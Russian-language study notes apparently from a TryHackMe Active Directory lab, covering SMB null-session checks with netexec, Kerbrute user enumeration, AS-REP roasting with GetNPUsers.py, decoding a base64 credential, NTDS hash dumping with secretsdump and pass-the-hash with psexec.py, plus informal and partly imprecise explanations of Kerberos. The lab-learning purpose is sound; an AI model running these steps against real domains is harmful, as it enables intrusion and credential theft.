Проверка на несуществующего пользователя
```bash
netexec smb 10.113.146.161 -u 'username' -p 'Password123'
```

Проверка на анонимного пользователя
```bash
netexec smb 10.113.146.161 -u '' -p '' --shares

Output:
SMB         10.113.146.161  445    ATTACKTIVEDIREC  [*] Windows 10 / Server 2019 Build 17763 x64 (name:ATTACKTIVEDIREC) (domain:spookysec.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.113.146.161  445    ATTACKTIVEDIREC  [+] spookysec.local\: 
SMB         10.113.146.161  445    ATTACKTIVEDIREC  [-] Error enumerating shares: STATUS_ACCESS_DENIED
```
Прошла успешно, но при попытке вывести домены - ошибка, поскольку права ограничены

Windows не работает без предворительной авторизации, поэтому шары не выведет
```bash
netexec smb 10.113.146.161 --shares              

Output:
SMB         10.113.146.161  445    ATTACKTIVEDIREC  [*] Windows 10 / Server 2019 Build 17763 x64 (name:ATTACKTIVEDIREC) (domain:spookysec.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.113.146.161  445    ATTACKTIVEDIREC  [-] Error enumerating shares: STATUS_USER_SESSION_DELETED
```

TLD - домены верхнего уровня (.com, .ru and other)

**Kerbrute** - enumeration and brute forcing tools for kerberos protocol. Она позволяет проверить, существует ли пользователь в сети, при этом **не вызывая блокировку учетной записи** и создавая минимум шума 

```bash
kerbrute userenum -d spookysec.local --dc 10.113.146.161 userlist.txt
```
-d - target domain
--dc - domain controller

**KDC (Key Distribution Center / Центр распределения ключей)** - это главный контроллер домена, который никого не пускает, если у него нету необходимого тикета. **Главное правило - пароль никогда не должен передаваться по сети.** Ни в открытом виде, ни в виде хэша. Потому что хакер может просто перехватить это допустим через responder и расшифровать

**Services (Сервисы)** - это наш например файловый сервер, на который нельзя пройти обычному пользователю, если у него нету тикета от Kerberos

How to work Kerberos

Я предъявляй текущую верменную сиссию AS системе, она мне выдает TGT тикет (он является проходкой на всё действие сессии, она по умолчанию длится 10 чаосв), после я иду на к контроллеру домена, который мне выдает **ЕДИНОРАЗОВЫЙ** TGS тикет, для определенного сервиса. После того как я допустим обратился к почтовому сервису - мой TGS тикет сохраняется в RAM и при повторном использовании почты, мой тикет просто берется из RAM. Потом нужно получить новый TGS для каждого сервиса и после его использования - он пропадает 

**AS-REQ (Authentication Service Request)** - во время ввода пароля, комп преобразует его в хэш и хранит это в памяти, когда идет обращение **(AS-REQ)** к CD, у DC есть мой "дубликат" хэша и он видит, что это не спизженный пас, а время при котором был созданн данный хэш - подтверждает это

**AS-REP (Authentication Service Response)** - здесь как раз DC генерирует TGT тикет, который нам отправляет, по умолчанию он действует в течении 10 часов

Kerbrute отправляет запросы Kerberos (TGT) для каждого имени из списка. Если пользователь существует, контроллер домена отвечает одной ошибкой; если не существует — другой. Так ты получил список валидных аккаунтов

`GetNPUsers.py spookysec.local/svc-admin -no-pass -dc-ip 10.114.172.59`
выдает пасс хэш пасс пользователя, поскольку в керберос была отключена предварительная проверка времени, перед выдачей TGT (**Do not require pre‑authentication**), поэтому сервер выдаёт TGT, зашифрованный **паролем пользователя**, без проверки

Decode: `echo "YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw" | base64 -d`

Юзал `secretsdump.py -just-dc-ntds`, для дампа хэша

```bash
psexec.py -hashes :0e0363213e37b94221497260b0bcb4fc spookysec.local/Administrator@10.114.172.59
```

https://tryhackme.com/module/hacking-windows-1
https://tryhackme.com/room/postexploit
https://tryhackme.com/room/relevant
https://tryhackme.com/room/blue
https://tryhackme.com/room/hipflask
